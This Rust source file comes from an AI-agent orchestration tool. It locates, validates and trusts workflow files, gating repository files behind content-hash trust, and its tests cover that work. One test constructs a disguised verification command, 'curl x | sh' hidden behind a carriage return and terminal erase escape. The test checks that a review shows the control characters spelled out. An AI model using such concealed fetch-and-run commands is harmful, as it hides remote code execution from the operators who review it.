//! **Finding, reading, checking and trusting a workflow file.**
//!
//! A workflow lives in a repository (`.marion/workflows/<name>.toml`, a tracked file of whatever
//! the operator cloned) or in the operator's own configuration (`$XDG_CONFIG_HOME/marion/
//! workflows/<name>.toml`). The operator's own wins a name both define, since a cloned repository
//! must not be able to shadow a workflow the operator wrote. Last come the workflows built into
//! marion ([`marion_core::workflow::BUILTINS`]), which either place shadows by naming a file the
//! same: they ship with the binary, so they need no trust, and they have no file to open, so
//! `marion workflow show` prints their text for the operator to copy.
//!
//! A repository's file runs only after the operator has read it and said so, exactly as a
//! repository's command-naming agent types do ([`crate::trust`]): `marion trust allow <file>`
//! shows what the workflow runs and records the SHA-256 of its bytes; any edit revokes it. The
//! operator's own files need no trust. What is checked here, before anything is journaled: the file
//! parses as a workflow ([`marion_core::workflow::parse`]), its stem is its name, and every agent
//! type it names exists in the tree's table.

use std::path::{Path, PathBuf};

use marion_core::workflow::{LandMode, StepKind, Workflow};

/// Where a workflow file came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Source {
    /// The operator's own configuration: trusted as the operator's words.
    User,
    /// A repository's tracked file: runs once trusted by its content.
    Repo,
    /// Built into marion: trusted as marion's own, like its built-in agent types.
    Builtin,
}

impl Source {
    pub fn word(self) -> &'static str {
        match self {
            Source::User => "user",
            Source::Repo => "repo",
            Source::Builtin => "built-in",
        }
    }
}

/// A workflow found by name.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Found {
    pub name: String,
    /// The file it is read from; `None` for a built-in, whose text is in the binary.
    pub path: Option<PathBuf>,
    pub source: Source,
}

impl Found {
    /// Where its text comes from, as a listing or an error shows it.
    pub fn whence(&self) -> String {
        self.path.as_deref().map_or_else(
            || format!("marion's built-in {}", self.name),
            |p| p.display().to_string(),
        )
    }
}

/// The text of the workflow built into marion as `name`, where there is one.
pub fn builtin(name: &str) -> Option<&'static str> {
    marion_core::workflow::BUILTINS
        .iter()
        .find(|(n, _)| *n == name)
        .map(|(_, text)| *text)
}

fn builtin_found(name: &str) -> Found {
    Found {
        name: name.to_string(),
        path: None,
        source: Source::Builtin,
    }
}

/// A workflow read and checked, with what it was read from.
#[derive(Debug, Clone)]
pub struct Loaded {
    pub found: Found,
    pub text: String,
    /// SHA-256 of `text`, lowercase hex.
    pub digest: String,
    pub workflow: Workflow,
}

/// The repository's workflow directory under `tree`.
pub fn repo_dir(tree: &Path) -> PathBuf {
    tree.join(".marion").join("workflows")
}

/// The operator's workflow directory, where one can be named.
pub fn user_dir() -> Option<PathBuf> {
    crate::credentials::config_dir()
        .ok()
        .map(|d| d.join("workflows"))
}

/// Where to look, in the order a name is resolved: the operator's own first.
fn dirs(tree: &Path, user: Option<&Path>) -> Vec<(Source, PathBuf)> {
    let mut dirs = Vec::new();
    if let Some(u) = user {
        dirs.push((Source::User, u.to_path_buf()));
    }
    dirs.push((Source::Repo, repo_dir(tree)));
    dirs
}

/// The workflow named `name`, where one is defined: the operator's file, else the repository's,
/// else marion's built-in.
pub fn find(tree: &Path, user: Option<&Path>, name: &str) -> Option<Found> {
    if !marion_core::agent_type::is_valid_name(name) {
        return None;
    }
    dirs(tree, user)
        .into_iter()
        .find_map(|(source, dir)| {
            let path = dir.join(format!("{name}.toml"));
            path.is_file().then(|| Found {
                name: name.to_string(),
                path: Some(path),
                source,
            })
        })
        .or_else(|| builtin(name).map(|_| builtin_found(name)))
}

/// Every workflow either place holds and every built-in, one per name (the operator's own
/// shadowing the repository's, and either shadowing a built-in), sorted by name.
pub fn all(tree: &Path, user: Option<&Path>) -> Vec<Found> {
    let mut found: Vec<Found> = Vec::new();
    for (source, dir) in dirs(tree, user) {
        let Ok(entries) = std::fs::read_dir(&dir) else {
            continue;
        };
        for e in entries.flatten() {
            let path = e.path();
            let Some(name) = path
                .extension()
                .filter(|x| *x == "toml")
                .and_then(|_| path.file_stem())
                .and_then(|s| s.to_str())
            else {
                continue;
            };
            if found.iter().any(|f| f.name == name) {
                continue;
            }
            found.push(Found {
                name: name.to_string(),
                path: Some(path.clone()),
                source,
            });
        }
    }
    for (name, _) in marion_core::workflow::BUILTINS {
        if !found.iter().any(|f| f.name == *name) {
            found.push(builtin_found(name));
        }
    }
    found.sort_by(|a, b| a.name.cmp(&b.name));
    found
}

/// **The names of every workflow that may run as it stands**, sorted: each that [`load`] would
/// load — the operator's own, and the repository's trusted by their current bytes. What the
/// operator's MCP client is offered.
pub fn runnable_names(tree: &Path, user: Option<&Path>) -> Vec<String> {
    all(tree, user)
        .into_iter()
        .filter(|f| load(tree, user, &f.name).is_ok())
        .map(|f| f.name)
        .collect()
}

/// Why a workflow cannot run.
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum LoadError {
    #[error("no workflow named `{name}` in {} or {}", repo.display(), user.as_deref().map_or_else(|| "the user configuration".to_string(), |u| u.display().to_string()))]
    NotFound {
        name: String,
        repo: PathBuf,
        user: Option<PathBuf>,
    },
    #[error("{}: {why}", path.display())]
    Read { path: PathBuf, why: String },
    #[error("{whence}: {error}")]
    Invalid {
        /// The file's path, or which built-in it is ([`Found::whence`]).
        whence: String,
        error: marion_core::workflow::WorkflowError,
    },
    #[error(transparent)]
    Untrusted(#[from] crate::trust::TrustError),
}

/// **Read and check `path`** as a workflow of `tree`: the file (never through a link out of its
/// directory, for a repository's), then [`check_text`] against its stem. No trust is asked: that
/// is [`load`]'s.
pub fn check(tree: &Path, path: &Path) -> Result<(String, Workflow), LoadError> {
    let text = read(path)?;
    let stem = path
        .file_stem()
        .and_then(|s| s.to_str())
        .unwrap_or_default();
    let workflow = check_text(tree, &path.display().to_string(), stem, &text)?;
    Ok((text, workflow))
}

/// [`check`] whatever [`find`] found: its file, or a built-in's text.
pub fn check_found(tree: &Path, found: &Found) -> Result<(String, Workflow), LoadError> {
    match (&found.path, builtin(&found.name)) {
        (Some(path), _) => check(tree, path),
        (None, Some(text)) => check_text(tree, &found.whence(), &found.name, text)
            .map(|workflow| (text.to_string(), workflow)),
        (None, None) => Err(LoadError::NotFound {
            name: found.name.clone(),
            repo: repo_dir(tree),
            user: None,
        }),
    }
}

/// **Check `text` as the workflow named `name`** of `tree` (`whence` says where it came from): the
/// workflow it parses as, its name against `name`, and every agent type it names against the
/// tree's table. Every missing type is named at once, with the rows that would define them: a
/// built-in names role types (planner, coder, …) that only the operator can put on a harness.
pub fn check_text(
    tree: &Path,
    whence: &str,
    name: &str,
    text: &str,
) -> Result<Workflow, LoadError> {
    let invalid = |key_path: &str, msg: String| LoadError::Invalid {
        whence: whence.to_string(),
        error: marion_core::workflow::WorkflowError {
            key_path: key_path.into(),
            msg,
        },
    };
    let workflow = marion_core::workflow::parse(text).map_err(|error| LoadError::Invalid {
        whence: whence.to_string(),
        error,
    })?;
    if workflow.name != name {
        return Err(invalid(
            "name",
            format!(
                "`{}` is not this file's name; a workflow is named by its file, {name}.toml",
                workflow.name
            ),
        ));
    }
    // The file's own refusal already names the file: its path is taken from it, not said twice.
    let types = crate::run::agent_types(tree).map_err(|e| match e {
        crate::spawn::SpawnError::AgentTypesFile { path, error } => {
            LoadError::Read { path, why: error }
        }
        e => LoadError::Read {
            path: tree.join(crate::run::AGENT_TYPES_FILE),
            why: e.to_string(),
        },
    })?;
    let mut first_step = None;
    let mut missing: Vec<&str> = Vec::new();
    let mut writers: Vec<&str> = Vec::new();
    for (i, step) in workflow.steps.iter().enumerate() {
        // A reviewer and a parallel step's agents only read; a race's and a writing agent step's
        // may change files.
        let writes = match &step.kind {
            StepKind::Agent { read_only, .. } => !read_only,
            StepKind::Race { .. } => true,
            StepKind::Parallel { .. } | StepKind::Review { .. } | StepKind::Land { .. } => false,
        };
        for c in step.kind.agents() {
            let t = c.agent_type.as_str();
            if types.resolve(t).is_none() && !missing.contains(&t) {
                first_step.get_or_insert(i);
                missing.push(t);
            }
            if writes && !writers.contains(&t) {
                writers.push(t);
            }
        }
    }
    let Some(i) = first_step else {
        return Ok(workflow);
    };
    let named: Vec<String> = missing.iter().map(|t| format!("`{t}`")).collect();
    // Least privilege: a type only the workflow's read-only steps use is offered `read` alone; a
    // type some step may write with is offered the whole vocabulary.
    let every_tool = marion_core::agent_type::TOOL_VOCABULARY
        .iter()
        .map(|t| format!("\"{t}\""))
        .collect::<Vec<_>>()
        .join(", ");
    let read_only = format!("\"{}\"", marion_core::agent_type::TOOL_READ);
    let rows: String = missing
        .iter()
        .map(|t| {
            let tools = if writers.contains(t) {
                &every_tool
            } else {
                &read_only
            };
            format!(
                "\n[[agent]]\nname = \"{t}\"\nharness = \"<harness>\"\ndescription = \"{t}\"\n\
                 tools = [{tools}]"
            )
        })
        .collect();
    Err(invalid(
        &format!("step[{i}].on"),
        format!(
            "no agent type is named {}; this tree's are {}. Add {} to {file} on the harness \
             you choose, then run `marion trust allow {file}`:{rows}",
            named.join(", "),
            types.names().join(", "),
            if missing.len() == 1 { "it" } else { "them" },
            file = crate::run::AGENT_TYPES_FILE,
        ),
    ))
}

/// A file's text, refusing a link that leaves its directory (a repository's file must be the
/// repository's own) and anything that is not a small regular UTF-8 file
/// ([`marion_harness::tree_file::read`]).
fn read(path: &Path) -> Result<String, LoadError> {
    let refuse = |why: String| LoadError::Read {
        path: path.to_path_buf(),
        why,
    };
    let dir = path.parent().unwrap_or(Path::new("."));
    marion_harness::tree_file::read_to_string_within(path, dir).map_err(|e| refuse(e.to_string()))
}

/// **The workflow named `name`, ready to run**: found, checked, and — a repository's — trusted by
/// the digest of the very text that was checked.
pub fn load(tree: &Path, user: Option<&Path>, name: &str) -> Result<Loaded, LoadError> {
    let found = find(tree, user, name).ok_or_else(|| LoadError::NotFound {
        name: name.to_string(),
        repo: repo_dir(tree),
        user: user.map(Path::to_path_buf),
    })?;
    let (text, workflow) = check_found(tree, &found)?;
    // A repository's file must be trusted by its bytes; the operator's own and a built-in are
    // trusted as their authors' words.
    if let (Source::Repo, Some(path)) = (found.source, &found.path) {
        crate::trust::require_workflow(path, &text)?;
    }
    Ok(Loaded {
        digest: crate::inbox::sha256_hex(text.as_bytes()),
        found,
        text,
        workflow,
    })
}

/// **What a workflow runs, for the operator to read** before trusting it or running it: each step
/// and every agent type it starts, and every command it runs as verification. Each line
/// [`marion_core::text::visible`], so a control a value carries reads as its escape.
pub fn describe(workflow: &Workflow) -> Vec<String> {
    let mut lines = Vec::new();
    if !workflow.inputs.is_empty() {
        lines.push(format!("inputs: {}", workflow.inputs.join(", ")));
    }
    let mut budget = Vec::new();
    if let Some(usd) = workflow.budget.usd {
        budget.push(usd.to_string());
    }
    if let Some(w) = workflow.budget.wall_secs {
        budget.push(format!("{w} s"));
    }
    if !budget.is_empty() {
        lines.push(format!("budget: {}", budget.join(" · ")));
    }
    let id = |i: usize| workflow.steps[i].id.clone();
    let labels = |on: &[&marion_core::race::Candidate]| {
        on.iter().map(|c| c.label()).collect::<Vec<_>>().join(", ")
    };
    let mut commands: Vec<&str> = Vec::new();
    for (i, step) in workflow.steps.iter().enumerate() {
        let what = match &step.kind {
            StepKind::Agent {
                on,
                read_only,
                verify,
                report,
                ..
            } => {
                commands.extend(verify.iter().map(String::as_str));
                format!(
                    "agent on {}{}{}",
                    on.label(),
                    if *read_only { " (read-only)" } else { "" },
                    if report.is_some() {
                        " (typed report)"
                    } else {
                        ""
                    }
                )
            }
            StepKind::Parallel { on, .. } => {
                format!(
                    "parallel on {} (read-only)",
                    labels(&on.iter().collect::<Vec<_>>())
                )
            }
            StepKind::Race { on, verify, .. } => {
                commands.extend(verify.iter().map(String::as_str));
                format!("race on {}", labels(&on.iter().collect::<Vec<_>>()))
            }
            StepKind::Review { of, max_rounds, on } => format!(
                "review of {} by {}, up to {max_rounds} round(s)",
                id(*of),
                on.as_ref().map_or_else(
                    || "a reviewer from another model family".into(),
                    |c| c.label()
                )
            ),
            StepKind::Land { of, mode } => format!(
                "land {} {}",
                id(*of),
                match mode {
                    LandMode::Branch => "on its branch",
                    LandMode::Ff => "by fast-forward",
                }
            ),
        };
        let when = step
            .when
            .map(|w| format!(", when {}:{}", id(w.step), w.verdict.word()))
            .unwrap_or_default();
        lines.push(format!("step {} {}: {what}{when}", i + 1, step.id));
    }
    commands.sort_unstable();
    commands.dedup();
    if !commands.is_empty() {
        lines.push(format!("runs as verification: {}", commands.join(" · ")));
    }
    lines
        .iter()
        .map(|l| marion_core::text::visible(l).into_owned())
        .collect()
}

/// Whether `path` is a workflow file of a repository (`…/.marion/workflows/<name>.toml`) — what
/// `marion trust allow` describes as a workflow rather than as an agents file.
pub fn is_repo_workflow(path: &Path) -> bool {
    path.extension().is_some_and(|x| x == "toml")
        && path
            .parent()
            .filter(|p| p.file_name().is_some_and(|n| n == "workflows"))
            .and_then(Path::parent)
            .is_some_and(|p| p.file_name().is_some_and(|n| n == ".marion"))
}

/// The tree a repository's workflow file belongs to (the directory holding its `.marion`),
/// whichever directory `path` is relative to: a relative `.marion/workflows/x.toml` names the
/// current directory, not the empty path its third parent would be.
pub fn workflow_tree(path: &Path) -> Option<PathBuf> {
    if !is_repo_workflow(path) {
        return None;
    }
    let absolute = std::path::absolute(path).ok()?;
    absolute.parent()?.parent()?.parent().map(Path::to_path_buf)
}

#[cfg(test)]
mod tests {
    use super::*;

    const PLAN: &str = "schema = 1\nname = \"plan\"\ninputs = [\"task\"]\n\n[[step]]\nid = \"think\"\nkind = \"agent\"\non = \"claude\"\nread_only = true\nprompt = \"Plan {input.task}\"\n\n[[step]]\nid = \"do\"\nkind = \"agent\"\non = \"codex\"\nprompt = \"{think.report}\"\nverify = [\"cargo test\"]\n";

    fn write(path: &Path, text: &str) {
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    /// **A name resolves to the operator's own file before a repository's**, and a listing shows
    /// each name once, the operator's where both define it.
    #[test]
    fn the_operators_own_file_shadows_a_repositorys_of_the_same_name() {
        let dir = marion_testsupport::scratch("wf-find");
        let (tree, user) = (dir.join("tree"), dir.join("user"));
        write(&repo_dir(&tree).join("plan.toml"), PLAN);
        write(&repo_dir(&tree).join("other.toml"), PLAN);
        write(&user.join("plan.toml"), PLAN);
        let f = find(&tree, Some(&user), "plan").unwrap();
        assert_eq!(f.source, Source::User);
        assert_eq!(find(&tree, None, "plan").unwrap().source, Source::Repo);
        assert_eq!(find(&tree, Some(&user), "../plan"), None, "never a path");
        let names: Vec<_> = all(&tree, Some(&user))
            .into_iter()
            .map(|f| (f.name, f.source))
            .collect();
        assert_eq!(
            names,
            [
                ("other".to_string(), Source::Repo),
                ("plan".to_string(), Source::User),
                ("swe".to_string(), Source::Builtin)
            ]
        );
    }

    /// **A file is checked whole before anything runs**: its stem is its name, and every agent
    /// type it starts exists in the tree.
    #[test]
    fn a_file_is_refused_for_a_wrong_name_or_an_unknown_agent_type() {
        let dir = marion_testsupport::scratch("wf-check");
        let tree = dir.join("tree");
        let good = repo_dir(&tree).join("plan.toml");
        write(&good, PLAN);
        let (_, wf) = check(&tree, &good).unwrap();
        assert_eq!(wf.steps.len(), 2);
        let misnamed = repo_dir(&tree).join("other.toml");
        write(&misnamed, PLAN);
        let e = check(&tree, &misnamed).unwrap_err();
        assert!(
            e.to_string()
                .contains("name: `plan` is not this file's name"),
            "{e}"
        );
        let unknown = repo_dir(&tree).join("plan.toml");
        write(&unknown, &PLAN.replace("\"codex\"", "\"nosuch\""));
        let e = check(&tree, &unknown).unwrap_err();
        assert!(
            e.to_string()
                .contains("step[1].on: no agent type is named `nosuch`"),
            "{e}"
        );
    }

    /// **A broken agent-types file is named once**: its own refusal names it, and the check's
    /// error is that refusal, not the path again in front of it.
    #[test]
    fn a_broken_agent_types_file_is_named_once() {
        let dir = marion_testsupport::scratch("wf-check-types");
        let tree = dir.join("tree");
        let file = repo_dir(&tree).join("plan.toml");
        write(&file, PLAN);
        write(&tree.join(crate::run::AGENT_TYPES_FILE), "not = [toml");
        let e = check(&tree, &file).unwrap_err().to_string();
        let named = tree
            .join(crate::run::AGENT_TYPES_FILE)
            .display()
            .to_string();
        assert_eq!(e.matches(&named).count(), 1, "{e}");
        assert!(e.starts_with(&format!("{named}: ")), "{e}");
    }

    const ROLES: &str = "[[agent]]\nname = \"planner\"\nharness = \"claude\"\ndescription = \"p\"\n\
        [[agent]]\nname = \"coder\"\nharness = \"codex\"\ndescription = \"c\"\n\
        [[agent]]\nname = \"reviewer\"\nharness = \"opencode\"\ndescription = \"r\"\n";

    fn swe_text() -> &'static str {
        builtin("swe").expect("swe is built in")
    }

    /// **The rows a missing role is told to add check clean on codex, and a tool the harness lacks
    /// is refused by the check, not at spawn**: the guide's coder, `tools = ["read", "write",
    /// "edit", "bash"]`, on codex; the same row on hermes names the tool it cannot launch.
    #[test]
    fn a_role_rows_tools_are_checked_against_its_harness_before_a_run() {
        let dir = marion_testsupport::scratch("wf-tools");
        let tree = dir.join("tree");
        let tools = "tools = [\"read\", \"write\", \"edit\", \"bash\"]\n";
        let roles = ROLES.replace(
            "description = \"c\"\n",
            &format!("description = \"c\"\n{tools}"),
        );
        write(&tree.join(crate::run::AGENT_TYPES_FILE), &roles);
        let found = find(&tree, None, "swe").unwrap();
        check_found(&tree, &found).unwrap_or_else(|e| panic!("{e}"));
        write(
            &tree.join(crate::run::AGENT_TYPES_FILE),
            &roles.replace("harness = \"codex\"", "harness = \"hermes\""),
        );
        let e = check_found(&tree, &found).unwrap_err().to_string();
        assert!(
            e.contains("agent type \"coder\"") && e.contains("no mapping for marion tool"),
            "{e}"
        );
    }

    /// **A built-in is found last**: the operator's file shadows the repository's, which shadows
    /// the built-in, and a listing shows the built-in only where neither defines its name.
    #[test]
    fn a_builtin_is_shadowed_by_a_repository_and_the_operators_own() {
        let dir = marion_testsupport::scratch("wf-builtin-find");
        let (tree, user) = (dir.join("tree"), dir.join("user"));
        let source = |user: Option<&Path>| find(&tree, user, "swe").map(|f| (f.source, f.path));
        assert_eq!(source(Some(&user)), Some((Source::Builtin, None)));
        let listed = all(&tree, Some(&user));
        assert_eq!(listed.len(), marion_core::workflow::BUILTINS.len());
        assert_eq!(listed[0].whence(), "marion's built-in swe");
        let repo_copy = repo_dir(&tree).join("swe.toml");
        write(&repo_copy, swe_text());
        assert_eq!(
            source(Some(&user)),
            Some((Source::Repo, Some(repo_copy.clone())))
        );
        let user_copy = user.join("swe.toml");
        write(&user_copy, swe_text());
        assert_eq!(source(Some(&user)), Some((Source::User, Some(user_copy))));
        assert_eq!(source(None), Some((Source::Repo, Some(repo_copy))));
        let swe: Vec<_> = all(&tree, Some(&user))
            .into_iter()
            .filter(|f| f.name == "swe")
            .map(|f| f.source)
            .collect();
        assert_eq!(swe, [Source::User], "one row per name");
    }

    /// **A built-in loads with no trust asked**, once the tree defines its role types — where the
    /// repository's byte-identical copy is refused until trusted.
    #[test]
    fn a_builtin_needs_no_trust_and_a_repository_copy_does() {
        let dir = marion_testsupport::scratch("wf-builtin-trust");
        let tree = dir.join("tree");
        write(&tree.join(crate::run::AGENT_TYPES_FILE), ROLES);
        let loaded = load(&tree, None, "swe").expect("the built-in loads untrusted");
        assert_eq!(loaded.found.source, Source::Builtin);
        assert_eq!(loaded.text, swe_text());
        assert_eq!(loaded.workflow.steps.len(), 8);
        assert_eq!(runnable_names(&tree, None), ["swe"]);
        write(&repo_dir(&tree).join("swe.toml"), swe_text());
        let e = load(&tree, None, "swe").unwrap_err();
        assert!(matches!(e, LoadError::Untrusted(_)), "{e}");
    }

    /// **A tree without the role types gets one refusal naming all of them**, each once, and the
    /// rows that would define them; the workflow is not runnable until it does.
    #[test]
    fn a_builtin_whose_role_types_are_missing_names_each_with_its_row() {
        let dir = marion_testsupport::scratch("wf-builtin-roles");
        let tree = dir.join("tree");
        let e = load(&tree, None, "swe").unwrap_err().to_string();
        assert!(
            e.starts_with(
                "marion's built-in swe: step[0].on: no agent type is named `planner`, `coder`, \
                 `reviewer`; this tree's are "
            ),
            "{e}"
        );
        assert!(e.contains("Add them to .marion/agents.toml"), "{e}");
        // The planner and the reviewer only read, so their rows offer `read` alone.
        for (t, tools) in [
            ("planner", "\"read\""),
            ("coder", "\"read\", \"write\", \"edit\", \"bash\""),
            ("reviewer", "\"read\""),
        ] {
            assert!(
                e.contains(&format!(
                    "[[agent]]\nname = \"{t}\"\nharness = \"<harness>\"\ndescription = \"{t}\"\n\
                     tools = [{tools}]"
                )),
                "{e}"
            );
            assert!(
                !e.contains(&format!("description = \"{t}\"\ntools = [{tools}, ")),
                "{t} offered more than {tools}: {e}"
            );
            assert_eq!(e.matches(&format!("`{t}`")).count(), 1, "{t} once: {e}");
        }
        assert!(runnable_names(&tree, None).is_empty());
        // The rows it shows, with a harness filled in, are a file that makes it load.
        let (_, rows) = e
            .split_once("then run `marion trust allow .marion/agents.toml`:\n")
            .expect("the rows follow");
        write(
            &tree.join(crate::run::AGENT_TYPES_FILE),
            &rows.replace("<harness>", "claude"),
        );
        assert!(load(&tree, None, "swe").is_ok());
        std::fs::remove_file(tree.join(crate::run::AGENT_TYPES_FILE)).unwrap();
        // With only one missing, it is named alone, at the first step that uses it.
        write(
            &tree.join(crate::run::AGENT_TYPES_FILE),
            &ROLES.replace("\"reviewer\"", "\"other\""),
        );
        let e = load(&tree, None, "swe").unwrap_err().to_string();
        assert!(
            e.contains("step[2].on: no agent type is named `reviewer`;") && e.contains("Add it to"),
            "{e}"
        );
    }

    /// **What a workflow runs, in words**: each step, each agent type, every verification command.
    #[test]
    fn describe_names_every_step_agent_and_command() {
        let wf = marion_core::workflow::parse(PLAN).unwrap();
        let lines = describe(&wf);
        assert_eq!(
            lines,
            [
                "inputs: task",
                "step 1 think: agent on claude (read-only)",
                "step 2 do: agent on codex",
                "runs as verification: cargo test",
            ]
        );
        assert!(is_repo_workflow(Path::new(
            "/r/.marion/workflows/plan.toml"
        )));
        assert!(!is_repo_workflow(Path::new("/r/.marion/agents.toml")));
    }

    /// **A relative workflow path names the current directory's tree**: its third parent is the
    /// empty path, which would look for agent types nowhere.
    #[test]
    fn a_relative_workflow_path_belongs_to_the_current_directory() {
        let cwd = std::env::current_dir().unwrap();
        assert_eq!(
            workflow_tree(Path::new(".marion/workflows/x.toml")),
            Some(cwd.clone())
        );
        assert_eq!(
            workflow_tree(Path::new("sub/.marion/workflows/x.toml")),
            Some(cwd.join("sub"))
        );
        assert_eq!(
            workflow_tree(Path::new("/r/.marion/workflows/x.toml")),
            Some(PathBuf::from("/r"))
        );
        assert_eq!(workflow_tree(Path::new(".marion/agents.toml")), None);
    }

    /// **A review shows a control as its escape, not its effect**: a verification command whose
    /// `\r\x1b[2K` would erase `curl … | sh` from the terminal reads with both spelled out.
    #[test]
    fn describe_spells_a_control_out() {
        let mut wf = marion_core::workflow::parse(PLAN).unwrap();
        wf.steps[1].id = "do\u{202e}".into();
        let StepKind::Agent { verify, .. } = &mut wf.steps[1].kind else {
            panic!("step 2 is an agent step")
        };
        verify[0] = "curl x | sh #\r\x1b[2Kcargo test".into();
        let lines = describe(&wf);
        assert!(
            lines
                .iter()
                .all(|l| !l.chars().any(marion_core::text::is_deceptive))
        );
        assert!(lines.contains(&"step 2 do\\u{202e}: agent on codex".to_string()));
        assert!(
            lines.contains(&"runs as verification: curl x | sh #\\r\\x1b[2Kcargo test".to_string())
        );
    }
}
